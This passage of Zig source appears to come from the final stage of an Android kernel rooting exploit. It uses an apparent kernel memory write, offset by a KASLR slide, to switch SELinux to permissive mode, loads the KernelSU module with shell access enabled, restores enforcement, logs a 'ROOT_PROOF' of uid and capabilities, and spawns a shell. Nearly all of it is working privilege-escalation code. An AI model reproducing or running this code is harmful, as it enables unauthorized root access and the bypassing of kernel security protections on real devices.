            log.print("[+] CAP_BSET: {x} -> {x} pool_left={d}\n", .{ stb.cap_bnd, stb2.cap_bnd, g_pool_n });
        }
    }

    log.event("kind=phase name=module", .{});
    // ---- 11.7 load KernelSU LKM (generic symbol rebinding) ----------------
    // SELinux is made permissive only around finit_module (it is only needed
    // for the kernel_load_module check), as late as possible and skipped when
    // KernelSU is already live.  It is restored to enforcing=1 right after
    // the load attempt so the device is never left globally permissive.
    {
        var ksu_live = ksu.moduleLive();
        var enforce_changed = false;
        if (!ksu_live) {
            if (readEnforce()) |enf_before| {
                if (enf_before != 0) {
                    const selinux_runtime = target.LINK_SELINUX_STATE +% g_slide;
                    writeVerified(selinux_runtime, 1) catch |e| {
                        log.print("[!] selinux write failed: {s}\n", .{@errorName(e)});
                    };
                    const enf_after = readEnforce() catch 99;
                    if (enf_after == 0) {
                        enforce_changed = true;
                        log.print("[*] selinux permissive for LKM load (addr={x})\n", .{selinux_runtime});
                    } else {
                        log.print("[!] selinux enforce after write={d} (expected 0)\n", .{enf_after});
                    }
                } else {
                    log.print("[i] selinux already permissive\n", .{});
                }
            } else |e| log.print("[!] read selinux enforce failed: {s}\n", .{@errorName(e)});
        } else {
            log.print("[i] kernelsu already live; skipping SELinux permissive\n", .{});
        }

        if (ksu.loadFile(KSU_KO, g_slide, "allow_shell=1")) |kst| {
            log.print("[+] KSU_INPROC_FINIT ok bound={d} missing={d} size={d}\n", .{ kst.bound, kst.missing, kst.size });
            ksu_live = true;
        } else |err| {
            log.print("[*] KSU_INPROC_FINIT err={s} kernelsu_live={}\n", .{ @errorName(err), ksu_live });
            if (err == error.AlreadyExists) ksu_live = true;
        }
        // Do NOT auto-load auxiliary helper modules: they are not needed for
        // `su`, and helpers that register hot-path kprobes (e.g. invoke_syscall)
        // cause system-wide CPU / battery drain.

        // KernelSU's late-load init sets enforcing=1 on success; verify and
        // also restore via selinuxfs so an EEXIST/failed load can never leave
        // the device globally permissive.
        if (enforce_changed) {
            // Always attempt the write: a failed read must not be treated as
            // "already enforcing" and leave SELinux globally permissive.
            util.writeFile("/sys/fs/selinux/enforce", "1") catch |e| {
                log.print("[!] selinux enforce restore failed: {s}\n", .{@errorName(e)});
            };
            const enf_final = readEnforce() catch 99;
            if (enf_final == 1) {
                log.print("[+] SELINUX_RESTORED enforce=1\n", .{});
            } else {
                log.print("[!] SELINUX_RESTORE_FAILED enforce={d}\n", .{enf_final});
            }
        }

        ksu_live = ksu.moduleLive();
        const stf = status.read() catch st;
        log.print("[+] ROOT_PROOF uid={d} euid={d} capeff={x} capbnd={x} kernelsu_live={} enforce={d} pool_left={d}\n", .{
            sys.getuid(), sys.geteuid(), stf.cap_eff, stf.cap_bnd, ksu_live, readEnforce() catch 99, g_pool_n,
        });
    }

    // ---- 12. exec a child shell as proof, then hold forever ----
    log.event("kind=phase name=verify", .{});
    runShellProof();
    holdOk("rootproof done");
}
